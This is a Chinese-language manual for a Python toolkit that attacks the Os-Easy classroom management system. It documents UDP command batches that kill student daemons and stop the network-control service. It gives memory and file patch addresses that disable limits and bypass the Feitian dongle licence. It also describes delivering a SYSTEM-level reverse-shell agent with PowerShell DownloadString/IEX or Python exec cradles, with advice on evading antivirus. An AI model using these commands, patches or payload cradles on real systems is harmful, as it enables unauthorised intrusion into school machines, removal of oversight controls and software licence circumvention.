三条全局快捷键：`Ctrl+S` 保存全部日志（打 zip）、`Ctrl+Q` 退出、`F5` 刷新当前页状态（解锁/补丁/ARP 等页支持，不支持的页会在状态栏说明）。其余是各页局部按键（回车执行、↑↓ 历史等），见「帮助 → 快捷键一览」。

> 诊断信息是为报障准备的：以前要用户手抄版本、系统位数、是否管理员、驱动在不在；现在一次复制粘贴即可。

### 附：局域网扫描对话框

不是页签，是各页「扫描」按钮弹出的对话框：扫完手动勾选，支持「仅 Os-Easy」，已勾选显示 ☑ / ☐
（早期用 `[x]`，在 clam 主题下像叉号，已统一成方框勾）。

![扫描](docs/screenshot-scan.png)

## 5. 批量目标（9030 / 8045）

“批量”只用于**无状态 UDP 命令总线**：9030 与 8045。9003 是长连接会话（教师/学生各一条），
ARP 针对单个受害机，都不使用批量字段。

### 语法

- 分隔符：逗号、分号、空格、换行
- 范围（末段简写）：10.0.0.5-20
- 范围（整段）：10.0.0.5-10.0.0.9
- 倒序自动翻转：10.0.0.20-18 等价于 18..20
- 保序去重：重复目标只发一次
- 只填主机/IP，**不含端口**；端口由固定协议端口或 CLI 的 --port 指定

示例：

    192.168.1.10-20, 192.168.1.30; 192.168.1.40
    10.0.0.5-10.0.0.9

### GUI

9030 页把“目标”和“批量”合并成了一个「目标/批量」输入框：只填一个 IP 时“发送”和
“发送到批量”等效；填列表/网段时“发送”只打第一个目标（日志会提示改用“发送到批量”），
“发送到批量”打全部。输入框下方实时显示“共 N 个目标”。8045 页与 9030 页完全一致，同样只有
一个「目标/批量」输入框。

- 9030 / 8045 页的“扫描局域网…”都在左上角「目标/批量」输入框右侧，扫描勾选结果直接填入该字段
- **“批量并发”默认 16**：并发只发生在“主机之间”，同一台机器上的预设步骤仍严格按序；
  50 台跑「停止网络管控」旧版串行约 130 s，现在约 5~10 s（受网络与目标响应影响）。
- 批量/预设完成后日志给出总耗时与成功/失败统计，便于判断是否有机器没收到。
- 8045 页的“发送/发送到批量/一键探测回包”都在右侧「发送报文」区块，紧贴日志，边发边看回包
- 报文只构造一次，逐目标各发一个 UDP 数据报
- 全程后台线程执行，界面不卡；日志逐目标打印结果，最后给“成功/失败/回包”与总耗时
- 单条“发送”与「预设组合」同样是异步的：点完立即返回，结果稍后出现在日志里
- “等待回包”只对目录中声明会回包的命令生效，超时按每个目标独立计算
- **右键菜单**全局生效：单行输入框（含 Agent 页命令框、扫描对话框的网段框等）与多行文本区
  （报文正文、Agent 命令输出、各页日志）都有；顺序照 Windows 惯例
  「撤消／剪切／复制／粘贴／删除 → 全选」，日志区末尾另加一项「清空」。
  未选中时“剪切/复制/删除”自动置灰，只读框里整列置灰，只读文本不出现剪切/粘贴
- **右键菜单**在 Windows 上走 `CreatePopupMenu + TrackPopupMenu`，是系统原生弹出菜单
- **顶部菜单栏（文件/帮助）在 Windows 上同样是 Win32 原生菜单**：Tk 的 Windows 端口用
  `CreateMenu / AppendMenu / SetMenu` 实现，不是 Tk 自绘；只有 Linux/macOS 才由 Tk 自己画，
  配色取自当前 ttk 主题。**仓库里的截图是在 Linux/xvfb 下拍的**，所以看起来是平灰的一行——
  那不是 Windows 上的实际观感
- 单行输入框文字超长时，拖选到左右边界会**连续平滑滚动**：ttk 自带实现是“拖出边界先僵
  300 ms、之后每 100 ms 才跳 2 个字符”，本工具换成每 15 ms 一档、离边界越远越快
  （1~4 字符/档），并沿用 ttk 的选区委派逻辑（`ttk::entry::DragTo`），选中范围不受影响
- 9030 高危/极高危命令仍需勾选“已获授权”

### CLI

    # 9030：对 .10-.20 与 .30 发 desktop-type，并收集回包
    python3 -m oseasy_toolkit mmpc --targets "192.168.1.10-20,192.168.1.30"         --type desktop-type --reply

    # 自定义端口（实验室/端口转发场景）
    python3 -m oseasy_toolkit mmpc --targets "127.0.0.1-3" --port 19030 --type desktop-type

    # 8045：对一段地址发 can-broadcast（无回包命令）
    python3 -m oseasy_toolkit liss --targets "10.0.0.5-10.0.0.9" --type can-broadcast

输出形如：

    [1/12] 192.168.1.10 → desktop-type (23 B)
        <- non-vdi
    [2/12] 192.168.1.11 → desktop-type (23 B)
        <- 无回包（超时）
    汇总: 12 个目标，成功 12，失败 0，回包 1

### 语义与限制

- 同一份 payload 广播到全部目标；9030 的 1023 字节上限、8045 的 1024 字节上限不变
  （两个值不是笔误，分别对应服务端 recv 缓冲与规范长度字段；定义在 core/limits.py，
  9030/8045/回归/GUI 预览全部引用它，不要再在各处写字面量）
- 回包类命令采用“收到首个回包后再留 50 ms”的策略，不再空等到整段超时；
  因此有应答的主机几乎瞬时返回，超时只发生在真正不回包的主机上
- 回包按来源地址归因，日志里显示 from；若网络存在 NAT/多宿主，来源可能与目标不一致
- 批量不支持“每目标不同端口/不同参数”；需要逐目标差异化时请写脚本调用
  core.net.parse_targets 与 features.mmpc9030.send_targets
- CLI 的 --targets 会覆盖 --host；--probe（8045）仍按单个 --host 运行

编程接口：

    from oseasy_toolkit.core.net import parse_targets
    from oseasy_toolkit.features.mmpc9030 import send_targets
    hosts = parse_targets("10.0.0.5-7")
    rows = send_targets(hosts, {"type": "desktop-type"}, want_reply=True)
    for host, res in rows:
        print(host, res["replies"])

### 9030 预设组合

“预设组合”在 9030 页中间列顶部（参数与报文正文之上），按组合整体风险要求授权/二次确认，
执行时可“停止预设”。“安全探测”只保留这一个入口：原来工具条上重复的那个按钮已合并进来。

| 预设 | 步骤 | 风险 | 恢复方式 |
|---|---|---|---|
| 安全探测 | desktop-type → terminal-mac → idv-terminal-mac（后台执行，不阻塞界面） | 低 | 无需 |
| 学生端退出 | quit-daemon → kill-student | 高 | 发 daemon 或重启 MMPC |
| 恢复守护 | daemon | 中 | — |
| SYSTEM 验证 | killallproc 写 C:\oe_test_9030.txt（whoami/ver） | 极高 | 删除测试文件 |
| 停止网络管控 | quit-daemon → kill-deviceControl → killallproc(sc stop oenetlimit) | 高 | daemon；sc start oenetlimit 或重启目标机 |

“停止网络管控”的执行逻辑：

1. quit-daemon 关闭学生端守护/保护，避免看门狗把 DeviceControl 再拉起来；
2. kill-deviceControl 终止当前 DeviceControl 进程；
3. killallproc 把 sc stop oenetlimit 写入 kill3.bat，以 SYSTEM 身份执行，停止 OeNetLimit 服务。

步骤间隔 0.8s，确保前一步生效后再执行下一步；恢复时先发 daemon，再按需 sc start oenetlimit。

CLI：

    python3 -m oseasy_toolkit mmpc --list-presets
    python3 -m oseasy_toolkit mmpc --preset stop-net-control \
        --targets "192.168.1.10-20" --yes

预设与批量共用目标语法；高/极高风险预设 CLI 需加 --yes 表示已获授权。

## 6. 局域网扫描与勾选

9030 与 8045 页的“扫描局域网…”都在左上角「目标/批量」输入框右侧；扫描完成后在结果表里手动勾选，
点“使用选中 (N)”把 IP 回填到「目标/批量」，再点“发送到批量”。

### 结果缓存

**扫完不用点“使用选中”，直接关掉也不会丢**：结果自动写入 `~/.oseasy_toolkit/scan_cache.json`
（目录可用环境变量 `OSEASY_CACHE_DIR` 覆盖），下次打开扫描页直接展示上次结果并标注扫描时间；
只有再点「开始扫描」才会重新扫。顶栏「清除缓存」只删本地记录，不影响扫描。

### 扫描方式（可按需选，默认 9030 寻呼）

| 模式 | 行为 | 254 台 / 64 并发的量级 | 适用 |
|---|---|---|---|
| `9030 寻呼`（默认） | 只向 9030 发一条查询，收到应答即判定在网 | ≈2 s | 判断在线最快最省 |
| `8045 寻呼` | 只向 8045 发查询（LissHelper 应答即在网） | ≈2 s | 只关心 LissHelper |
| `Os-Easy 三重指纹` | 9030 + 8045 + 9003 | ≈3 s | 需区分组件类型 |
| `综合` | ping + 三重指纹 + ARP 兜底 | ≈8 s | 需要最全信息 |
| `仅 ping` | 只发 ICMP（系统 ping，无需 root） | ≈4 s | 只想看存活 |
| `仅 ARP` | 只读本机 ARP 缓存，不发包 | <1 s | 即时查看、零流量 |

网段识别：Linux 读 `ip -4 addr`，Windows 读 `ipconfig`，默认取包含本机 IP 的 /24。

### 结果列的含义

| 列 | 含义 |
|---|---|
| 延迟ms | ICMP 往返时延；同网段常见 `<1`（原始输出就是 `<1ms`，不伪造成 0.0）；`-` 表示没测 ICMP |
| 判定 | `Os-Easy 终端` / `在线（未识别）` / `仅 ARP` |
| 置信度 | 协议应答=高；ICMP=中；仅 ARP=低（可点表头排序，一眼看出哪些行只是猜的） |
| 依据 | 这次靠哪几种证据认定：`9030`、`8045`、`9003`、`ICMP`、`ARP` |
| 详情 | 中文解释，例如 `9030 应答 non-vdi（本地桌面（非 VDI））`、`8045 应答 failed（LissHelper 在运行，但未加载 LISS SDK）`、`9003 可连接（教师端主通道）` |

更完整的词表在扫描对话框顶栏「说明」里。

### 注意事项

- **9003 探测会自动跳过本机 IP**：教师端按“对端 IP”记节点，同一 IP 再连一次会踢掉该 IP 上的已有会话
  （约 1~2 秒掉线）。跳过自身即可避免这种自伤；如需探测其它机器 9003，请自己确认不影响其会话。
- 9030 / 8045 寻呼只做一次问答，不改变任何状态，可安全使用。
- 仅 ARP 模式的结果可能含过期条目（缓存未老化）。

### GUI 操作

- 单击行首“选”列切换勾选；双击整行也可切换；`Ctrl+A` 全选
- 按钮：全选 / 清空选择 / 仅 Os-Easy / 复制 IP / 导出…（CSV·JSON）/ 清除缓存
- 表头可点击排序（IP / 延迟 / 判定 / 依据…）
- 扫描在后台执行，可“停止”；进度条给出已扫数量与预计剩余时间
- 必须先勾选“仅扫描已授权网段”

### CLI

    # 默认用 9030 寻呼扫整个 /24（最快）
    python3 -m oseasy_toolkit scan --cidr 192.168.1.0/24

    # 只找 Os-Easy，并输出每行一个 IP
    python3 -m oseasy_toolkit scan --cidr 192.168.1.0/24 --mode os-easy --print-hosts --yes

    # 扫描结果直接管道给 9030 批量
    TARGETS=$(python3 -m oseasy_toolkit scan --cidr 192.168.1.0/24 \
        --os-easy-only --print-hosts --yes)
    python3 -m oseasy_toolkit mmpc --targets "$TARGETS" --type desktop-type --reply

    # 保存 JSON（含 MAC/延迟/依据/详情）
    python3 -m oseasy_toolkit scan --cidr 192.168.1.0/24 --json scan.json --yes

参数：`--mode` 取 `udp9030|udp8045|os-easy|auto|icmp|arp`（默认 `udp9030`）；
`--targets` 可代替 `--cidr`（支持逗号与范围），**两者互斥**，同时给出会被 argparse 直接拒绝
（都不给=自动识别本机所在网段）；`--timeout` 默认 0.7s；`--workers` 默认 64；
`--mmpc-port/--liss-port/--teacher-port` 便于实验环境。

教师端端口是探测参数、不是协议常量：结果里只记"有教师端通道在监听"这一事实，
具体端口号从 `ports` 字典取，所以改 `--teacher-port 9001` 后表格"依据"列与详情里
显示的就是 9001，不会仍旧写 9003（旧版缓存里的 `9003` 证据键仍然能显示）。

### 限制

- 默认上限 1024 个地址（约 /22）；更大的网段会被拒绝，请拆分后扫描
- ICMP 被防火墙拦截时，仍可能通过 9030/8045/9003 或 ARP 发现
- 协议探测会向目标发送少量 UDP/TCP 报文；只对授权网段使用
- Windows 的 ipconfig 解析在双网卡/双语系统上可能不完整，可手动填 CIDR

## 7. 补丁页（文件 / MMPC / 内存）

补丁页由三部分组成：顶部体检表（文件方案、扩展目标、MMPC 文件 patch）、右侧详情与日志、
底部工具页（内存 patch / 备份管理 / 密码 / 解锁 / 假截图 / 广播窗口化）。
其中「假截图」当前**默认拒绝写入**（见 §12），点下去会在日志里说明原因，不会动目标文件。

### 体检表

- 点行**任意位置**即切换勾选（☑/☐），双击或在右栏查看详情；空格也可切换当前行
- 列：状态 / 名称 / 类型 / 目标文件 / 备注（重启生效、需先停服务等）
- 顶部筛选：全部 / 未修改 / 已修改 / 文件缺失 / 异常；右侧搜索框匹配名称、键名、文件名与说明
- 「全选可应用」只勾状态为“未修改”的项，已修改与文件缺失自动排除
- 状态颜色：未修改=蓝、已修改=绿、缺失或字节不符=红
- 报告带缓存（以每个目标文件的 mtime/size 为签名）：勾选、筛选、切换不再重复读盘，
  文件被应用/还原或外部修改后自动重算

### 应用 / 还原

1. 勾选后点「应用选中」，先弹清单预览：将改哪些文件、是否含“需先停 MMPC 服务”的项；
2. 后台逐项执行，进度条显示 `x/N`，每完成一项即回写该行状态；
3. 结束给出汇总（成功 N、失败 M 并列出失败键名），失败项标红；
4. 「还原选中」用 `.bak` 覆盖回原文件，同样走后台与进度；
5. 首次应用自动生成 `<文件>.bak`，可用「备份全部回滚」一次性回滚目录内所有备份。

### 备份管理

- 列出目录下全部 `.bak`：大小、时间、原文件是否还在
- 支持回滚选中备份、删除选中备份（删除后不可再回滚）
- CLI 对应：`--backups` 与 `--rollback-all`

### 内存 patch（运行时）

内存 patch 通过 `OpenProcess` + `ReadProcessMemory`/`WriteProcessMemory` 直接改目标进程代码，
**重启进程即失效**，不落盘、不需要停服务。9 条规格见
[catalog 数据表](oseasy_toolkit/patch/tables.py)（`MEM_PATCHES`）。

GUI：内存 patch 子页 → 勾选多行 → 「启用选中」/「还原选中」；表格显示
进程、模块、**文件偏移（RVA 映射）、锚点命中次数**，并标出模块缺失项。

CLI：

    python3 -m oseasy_toolkit patch --mem maxconnect   # 启用（也可用编号 ⑥）
    python3 -m oseasy_toolkit patch --mem-restore maxconnect
    python3 -m oseasy_toolkit patch --list             # 列出可应用项与当前状态（表格）

补丁子命令的**操作开关互斥**：`--list/--verify/--apply/--restore/--mem/--mem-restore/ 等同时给多个会被
argparse 直接拒绝，不再出现"给了 `--apply` 又给 `--restore` 时后者被静默忽略"的情况。

    # 体检 / 导出 / 批量（不含需停服务的 MMPC 文件 patch）
    python3 -m oseasy_toolkit patch --dir ... --verify
    python3 -m oseasy_toolkit patch --dir ... --export report.json
    python3 -m oseasy_toolkit patch --dir ... --apply-safe --dry-run   # 只预览
    python3 -m oseasy_toolkit patch --dir ... --apply-safe             # 实际应用
    python3 -m oseasy_toolkit patch --dir ... --backups                # 列出备份
    python3 -m oseasy_toolkit patch --dir ... --rollback-all           # 全部回滚

### 多点补丁（⑦ 连接数 / ⑨ 关机拦截）

有些限制不是"一条跳转"能关掉的。两份逆向报告：
[maxconnect.md](docs/analysis/maxconnect.md)、[noshutdown.md](docs/analysis/noshutdown.md)。

| 补丁 | 写入点 | 为什么需要多点 |
|---|---|---|
| ⑦ 连接数上限 | RVA 0x9F520：jge → NOP×6；RVA 0x9E22B：jnz +0x60 → jmp +0x74 | 状态型限制：进程一旦进入"拒绝泵"自循环，只改接受链的 jge 不会恢复（那段代码已不再被调度） |
| ⑨ 关机拦截 | RVA 0xA9660：入口 → xor eax,eax; ret；锚点起于 RVA 0xA977F、在 0xA9784 处把 call shutdown 解析器改 NOP×5 | 关机走 shutdown.exe、重启走 ExitWindowsEx，是两条独立链，必须分别封 |

行为约定：

- 启用一条内存补丁会**自动打全部写入点**，日志按 [1/2]、[2/2] 逐点显示；
- 任一写入点失败即整体判失败（fail-closed），不会留下"半打"状态；
- 同名进程多开时对**每个 PID** 依次处理（日志标注"多实例，逐个处理"）；
- 文件 patch 的 ⑨ 也已同步补上 shutdown.exe 调用点，两条链一起封。

### 关机 / 重启 / 重启外壳：三条不同链路

逆向结论见 [shutdown-restart-chains.md](docs/analysis/shutdown-restart-chains.md)。

| 9003 命令 | 学生端处理 | 实际动作 |
|---|---|---|
| 0x28（关机） | 0x4A6A30 → 0x4A9750 | SYS_RunCommand(0, "shutdown -s -t 1") → shutdown.exe |
| 0x27（重启） | 0x4A64B0 → FUN_4a9660(0) | ExitWindowsEx(0x6, 0) |
| 0x0D 远程命令名为 ReStart | 0x4A64F0 → FUN_4a9660 | 同上（ExitWindowsEx 重启） |
| 0x29（重启外壳） | 0x494E89 内联分支 | taskkill explorer + 重新拉起 explorer.exe |

由此可解释实测现象：**IFEO 劫持 shutdown.exe 只拦得住 0x28，拦不住 0x27**；而 ⑨ 的两个站点分别封锁
0x27/0x0D-ReStart（0xA9660）与 0x28（0xA9784）。0x29 只重启外壳、不重启整机，不在补丁范围内。

> 修正记录：上一版把第二个关机点打在 RVA 0xA9775（那是 call 0x4A7410 的**回执**调用），
> 真正的 shutdown 调用在 RVA 0xA9784（call 0x4A74D0）。已在数据表中改正。

### 加密狗（Feitian ET99）

教师端三重授权（狗 / 授权文件 / 云端），狗是 **Feitian ET99 USB**（VID 0x096E、PID 0x0303），
驱动层 FT_ET99_API.dll、业务层 EncryptImpLib.dll。逆向报告：
[dongle-teacher-flow.md](docs/analysis/dongle-teacher-flow.md)、[dongle-auth-state.md](docs/analysis/dongle-auth-state.md)。

Teacher 侧状态机（Teacher.exe FUN_0055a900，状态由 EncryptImpLib 回调传入，读不到返回值）：

| state | 行为 |
|---|---|
| 0 | 弹"未找到加密狗，请与厂家联系" |
| 1 | 试用（弹"仅支持 5 个学生机链接"类提示） |
| 2 | 静默放行（有效授权） |
| 3 | 弹"加密狗授权无效，程序即将自动关闭"，随后 **TerminateProcess 自杀** |

弹窗路径还会 EnableWindow(主窗口, FALSE)，所以"弹窗但进程活着"依然无法操作 —— 这就是
"错误 patch 狗 → 强制激活、进不去"的真实机制（不是写标志位）。

本工具新增两个补丁（文件方案与内存补丁同款）：

- ⑱ dog_callback_stub：把 Teacher 注册给 EncryptImpLib 的回调指针 0x0055A900 改指到文件里已有的
  xor eax,eax; ret 桩（0x5CDA40），不弹窗、不禁用主窗口、也不动狗检测函数；
- ⑲ dog_no_selfkill：把 FUN_0055a900 里 state==3 分支的 call TerminateProcess 改成 NOP
  （弹窗可能仍出现，作为兜底/诊断用）。

组合建议：⑱（或文件方案 dog_callback_stub）解决"进不去"；无狗时点数上限由试用态决定，
再用 ⑦ / 文件方案 max_connect 解除。**⑱ 属实验性补丁**：桩化后 Teacher 拿不到狗状态，
个别初始化可能被跳过，请先在小范围实测登录与主界面功能，异常时改用 ⑲ 观察。

### 已修正的规格错误（数据表）

这些是**数据表里的地址错误**，不是工具逻辑问题；修正后对应补丁才真正生效：

| 补丁 | 旧值 | 修正值 | 原因 |
|---|---|---|---|
| ⑨ 关机（第二站点） | rva 0xA9784 | rva 0xA977F（anchor_off 5） | 0xA9784 是 call 指令本身，锚点从 0xA977F 的 push 开始 |
| ⑬ 停止截屏 | rva 0x2C886 | rva 0x2C87F | 取成了锚点内部 jnz 的位置，漏算 anchor_off 的 7 字节 |
| ⑭ 不锁键鼠 | rva 0x1A210 | rva 0x1AE10 | 误用文件偏移（差 0xC00 节映射） |
| ⑯ 广播窗口化 | rva 0x193D7 | rva 0x19FD7 | 同上 |
| ⑰ 不切桌面 | rva 0xEF5A | rva 0xFB5A | 同上 |
| ⑧ 学生端密码 | 锚点 558bec6aff681caf5600 | 558bec6aff68 | 锚点含 push 绝对地址，ASLR 后被重定位 |
| ⑨ 关机（站点2） | 锚点 68c87c5800e847ddffff @0xA977F | e847ddffff @0xA9784 | 同上（push "shutdown -s -t 1" 地址） |
| ⑱ 狗回调 | 锚点 c785e4f7ffff00a95500 | c785e4f7ffff（anchor_off=6） | 同上（mov imm32 回调地址） |

自检里新增 **内存站点 rva/锚点一致**：遍历所有内存补丁站点，校验“样本 rva 处必须正好是锚点起点、
rva+anchor_off 处必须是 orig”。这类错误以后会被测试直接挡住。

### 执行流程

1. 按 `proc` 找 PID（Toolhelp 快照；同名多实例时逐个处理）；
2. 按 `module` 取模块基址（Toolhelp，失败时回退 psapi；64 位宿主枚举 32 位进程会叠加
   `TH32CS_SNAPMODULE32`）；
3. 读内存校验锚点 → 校验入口特征（`sanity`）→ `VirtualProtectEx` → 写补丁 → 回读验证；
4. 已是目标态时跳过（幂等），可随时「还原」写回原始字节。

### 排错

| 日志 | 含义 | 处理 |
|---|---|---|
| `仅支持 Windows（当前平台: ...）` | 在 Linux/macOS 上点了内存 patch | 只能在 Windows 目标机运行 |
| `未找到 MMPC.exe 进程` | 目标进程未运行 | 先启动学生端/教师端对应进程 |
| `未找到模块 xxx（是否已加载？）` | 进程在但模块未加载 | 等进程完全起来，或确认版本 |
| `锚点不匹配！`（同一文件在磁盘上比对却正常） | **锚点里含绝对地址立即数**，ASLR 重定位后变了 | 改用不含绝对地址的锚点（函数头 / call rel32 / 寄存器寻址），见"已修正的规格错误" |
| `锚点不匹配！`（磁盘也不匹配） | 客户端版本不同 | 用 `--list` 核对版本，必要时重算规格 |
| `OpenProcess 失败 (error=0x00000005)` | 权限不足 | 以管理员运行，服务进程需 SYSTEM |
| `has no attribute 'mem_patch_full'` | 入口缺失（旧版本缺陷，已修复） | 更新到当前版本；`tests/smoke.py` 已加接口完整性回归 |

---

## 8. SYSTEM Agent（远程会话）

投放后在目标机以 SYSTEM 身份建立一条反向 TCP 会话，用于取证与运维：执行命令、浏览/传输文件、
截图。GUI 与 CLI 共用 [services/agent.py](oseasy_toolkit/services/agent.py)，
投放报文仍是 9030 的 `killallproc`。

### 一键投放

1. 勾选「已获授权」，填目标 IP；
2. 点「投放 Agent」（端口自动挑选，无需手工指定）；
3. 状态灯按 `投放中 → 等待反连 Ns → 已连接` 变化，反连成功即自动连接、自动列出当前目录。

需要固定端口时取消「自动端口」，填脚本 HTTP / 反连；状态栏会显示实际使用的两个端口。
（早期版本还有一个「回传 HTTP」端口，实际没有任何代码往里投递数据，已删除。）
「取消」停止本次投放并关闭本地服务；「断开」结束会话（可再投放）。

### 目标端模式：PowerShell / Python

投放条上有「目标端模式」，两种模式的**链路完全相同**（本机 HTTP 分发 → 9030 killallproc 拉起 →
目标端回连），只是目标端用哪个解释器跑脚本：

| | PowerShell（默认） | Python |
|---|---|---|
| 依赖 | 系统自带 PowerShell 5.1+ | 目标机有 python 3.8+（**PATH 或绝对路径**，见下节） |
| 启动命令 | `IEX((New-Object Net.WebClient).DownloadString(...))` | `"C:\...\python.exe" -c "import urllib.request;exec(...)"` |
| 执行策略 | 受 `-ExecutionPolicy Bypass` 与组策略影响 | 不受执行策略影响 |
| 特征串 | IEX / DownloadString 等易被拦 | 无 PowerShell 特征，但 python 启动本身可能被策略拦 |
| 截图 | 支持 | 支持（ctypes + GDI，标准库 zlib 编码 PNG） |
| 适用 | 通用首选 | 学校机房等已预装 Python 的环境 |

Python 模式的解释器可选 `auto / python / py -3 / python3`。`auto` 拼成：

    py -3 -c ... || python3 -c ... || python -c ... || powershell ... DownloadString('.../agent.ps1')

**顺序为什么是 `py -3` 打头**：`py` 是 Windows 的 PEP 397 启动器，`-3` 只会拉起 Python 3；
而 PATH 里的 `python` 可能是 Python 2（老教学镜像里很常见，`import urllib.request` 当场失败），
也可能只是 Microsoft Store 的「应用执行别名」——跑起来什么也不干、退出码还是 0，`||` 不会再往下走。

**末段是 PowerShell 兜底**：Python 模式会同时把 `/agent.py` 与 `/agent.ps1` 都挂到脚本服务上，
目标机解释器全都不对时最后一条命令仍能用 PowerShell 版连回来，而不是「投放成功但永远等不到反连」。
目标机实际下载了哪一份脚本会写进会话日志（`目标机已下载 /agent.ps1`），下发命令原文也会打印一行，
排查时不用再猜链路上哪一段断了。整条命令仍远小于 9030 单包 1023 B（实测 537 B）。

### Python 模式连不上：为什么「装在 Program Files」也可能无效

> **安装目录默认值**：`C:\Program Files (x86)\Os-Easy\os-easy multicast teaching system`。
> 教学系统全是 32 位程序，运维口中的「装在 Program Files」实际就是这个 `(x86)` 目录；
> 界面目录框在探测不到时会预填它，64 位安装与 `D:` 盘安装只作后备候选（见 `core/ospaths.py`）。

**现象**：交互式 cmd 里敲 `python` 能进 REPL，但 Python 模式投放到同一台机器毫无反应；
换成 PowerShell 模式立刻就能反连，且机房所有机器表现一致。

**先说结论**：这不只是「装在 `%LOCALAPPDATA%` 所以 SYSTEM 看不到」那一种情况。
即使 python 规规矩矩装在 `C:\Program Files\Python3xx` 并写进了**系统** PATH，
仍然可能失败。`kill3.bat` 由 **9030 服务以 SYSTEM 身份**执行，与桌面会话中以当前用户身份启动的 cmd 至少有三处不同：

| # | 机制 | 为什么装在 Program Files 也躲不过 | 怎么确认 |
|---|---|---|---|
| ① | **PATH 是服务启动时的快照** | 服务进程的环境块在它启动那一刻就固定了。python 是在服务启动**之后**装的 → 系统 PATH 里有，但服务（及其子 cmd）那份副本里没有 | 文件里 `ENV PATH` 段没有 Python 目录，而 `REG PATH` 段有 |
| ② | **WOW64 重定向** | 9030 服务若是 32 位进程，它拉起的 `cmd.exe` 也是 32 位；32 位进程访问 `C:\Program Files` 会被重定向到 `C:\Program Files (x86)`，PATH 里那条 64 位路径就找不到文件 | `PF=` 与 `PF64=` 不同且 `ARCH=x86 / WOW=AMD64`；`dir` 用 `%ProgramW6432%` 才看得到真实目录 |
| ③ | **per-user 安装（含 Store 版）** | python.org 安装器「Install Now」默认就装到当前用户的 `%LOCALAPPDATA%\Programs\Python\Python3xx`，只写用户 PATH；Store 版是 `WindowsApps` 别名，按用户注册 | `where python` 指向 `%LOCALAPPDATA%\...` 或 `...\WindowsApps\python.exe` |

PS 模式不受这三条影响，是因为 `powershell.exe` 永远在 `System32` 里，与 PATH 无关。

另有一种情形：`where python` 能找到、`python -V` 却报「拒绝访问」，那是 AppLocker/WDAC
把 `python.exe` 按发布者或路径策略拦了——这种只能换目录或让管理员放行。

### 探测：结果自动回传，不用去目标机翻文件

GUI：目标端模式选 Python → 点「探测」。过程是：

1. 本机起两个临时服务：脚本分发（HTTP）与报告收集（HTTP）；
2. 通过 9030 `killallproc` 让目标机用 PowerShell 拉取并执行探测脚本（与 PS 模式同一条链路，**不写任何文件到目标机磁盘**）；
3. 探测脚本在 SYSTEM 上下文里采集事实，base64 后 **POST 回本机收集端口**；
4. 本机收到后自动判读，弹出结论窗口（结论在上、原始报告在下，「复制报告」可整段带走）。

探测脚本是**纯 ASCII**（校方要求：bat/脚本里中文必然乱码），内容：

    WHOAMI / IS64PROC / OS64 / ARCH / ARCHWOW
    PF / PF64                    当前进程视图 与 真实 64 位目录
    WHERE_PYTHON / WHERE_PY / PY_V / PY3_V
    DIR_PF64 / DIR_C             按 %ProgramW6432% 与 C:\ 列 python 目录
    REG_INSTALL                  HKLM\SOFTWARE\Python\PythonCore 的 InstallPath
    ENV_PATH                     服务继承的 PATH（快照）
    REG_PATH                     注册表里的当前系统 PATH

自动判读的七种结论：

| code | 含义 | 处理 |
|---|---|---|
| `stale_path` | 注册表 PATH 有 python，服务继承的 PATH 没有 | 重启 9030 服务/整机 |
| `wow64` | 32 位会话，`C:\Program Files` 被重定向 | 填 `%ProgramW6432%` 下 python.exe 绝对路径 |
| `user_path` | 只在某个用户目录（%LOCALAPPDATA%） | 填绝对路径；机房建议 per-machine 安装 |
| `store` | PATH 里是 Store 应用别名 | 同上，或改装 python.org 版 |
| `blocked` | 能找到但执行被拒（AppLocker/WDAC/杀软） | 管理员放行，或继续用 PS 模式 |
| `not_installed` | 完全没找到 | 装 per-machine 版后重启服务 |
| `ok` | SYSTEM 下 python 可执行 | 检查本机端口/防火墙与反连端口 |

没收到回传时，会话日志会区分两种情况：

- **目标机没下载探测脚本** → PowerShell 链路没跑起来（ExecutionPolicy / 杀软拦 IEX / 目标机访问不到本机 HTTP 端口）；
- **下载了但没回传** → 脚本执行了，但本机收集端口不通或被拦（脚本已显式 `Proxy = $null`，避免机房代理吃掉回连）。

填「解释器路径」可绕开 PATH：命令变成 `"C:\...\python.exe" -c "..."`，
路径记在 `~/.oseasy_toolkit/prefs.json`，配置相同的机器可复用。CLI 等价参数 `--py-exe`。

### 关于杀软

PS 模式被杀软拦的典型弹窗是 `C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` 被阻止——
`-WindowStyle Hidden` + `-ExecutionPolicy Bypass` + `DownloadString` 这套组合本身就是启发式特征。
Python 模式不产生 powershell 进程，脚本经 `urllib` 读进内存 `exec()`，不落盘。

因此「失败时回退 PowerShell」**默认关闭**：勾上它等于把被拦的那条命令又接回尾部。
只有在「杀软不拦 powershell、只是 python 环境不确定」时才需要打开。

    # GUI：目标端模式 Python → 解释器路径填绝对路径 → 投放
    # CLI：
    python3 -m oseasy_toolkit agent --host 10.13.0.57 --mode python \
        --py-exe "C:\Users\jszx\AppData\Local\Programs\Python\Python39\python.exe" --yes

### 命令终端

「命令终端」是终端配色：深色背景 + 浅色文字，命令回显青色、错误行红色；Windows 侧输出的
CRLF 会先归一化，不会出现小方块。

**输入的必须是 cmd 命令，不是 PowerShell。** 两种目标端模式最终都交给 cmd.exe /c：
PowerShell 模式脚本里是 `& cmd.exe /c $cmd`，Python 模式是 `subprocess.Popen(cmd, shell=True)`。

| 可以 | 不可以 |
|---|---|
| `whoami`、`ipconfig /all`、`sc query oenetlimit`、`tasklist` | `Get-Process`、`Get-ChildItem` 等 PowerShell cmdlet |
| 管道与重定向：`netstat -ano \| findstr LISTENING`、`dir > C:\\a.txt` | PowerShell 变量、`$_` 管道对象 |
| `&&` 串联多条，例如 `ipconfig /all && whoami` | — |

确实需要 PowerShell 时，把整条包一层：
`powershell -NoProfile -Command "Get-Process | Select-Object -First 5"`。
输出为追加模式，↑↓ 取历史，Enter 直接执行；Python 模式单条命令超时 120 s。
    python3 -m oseasy_toolkit agent --host 10.13.0.57 --mode python --interp "py -3" --yes --ls "C:/"

两种模式的脚本分别在 [agent.py](oseasy_toolkit/services/agent.py)（AGENT_PS）与
[agent_py.py](oseasy_toolkit/services/agent_py.py)（AGENT_PY），行协议一致，GUI/CLI 行为无差别。

### 命令终端

- 常用命令下拉（whoami / ipconfig / tasklist / netstat / query user / 服务与防火墙状态 …），选中即填入；
- `↑`/`↓` 取历史，Enter 直接执行；
- 输出为**追加**模式，不会覆盖上一次结果；支持「复制」「保存会话」。

### 文件浏览

- 双击目录进入、双击文件下载；「↑」返回上级；
- 下载**不需要手填大小**（自动取远端 stat）；
- 上传写入当前目录；底部进度条显示传输百分比；
- 删除/重命名/复制均有二次确认（删除还会标注目录或文件）。

### 稳定性

- 连接后每 5 秒心跳（PING/PONG），失败即把状态改为「连接已断开」并提示重新投放；
